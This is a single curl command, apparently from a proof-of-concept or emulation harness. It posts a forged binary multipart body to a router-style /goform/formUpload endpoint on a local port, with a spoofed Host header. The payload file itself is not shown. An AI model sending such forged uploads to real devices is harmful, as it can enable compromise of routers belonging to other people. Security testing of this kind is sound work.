curl -q --noproxy '*' --http1.1 -sS --raw -i --connect-timeout 5 --max-time 150 -H 'Host: 192.168.0.1' -H 'Connection: close' -H Expect: -w '%{http_code} %{size_download} %{time_total}
' -H 'Content-Type: multipart/form-data; boundary=----PoCboundary' --data-binary @out/fs_bodies/forged.bin.body http://127.0.0.1:46349/goform/formUpload
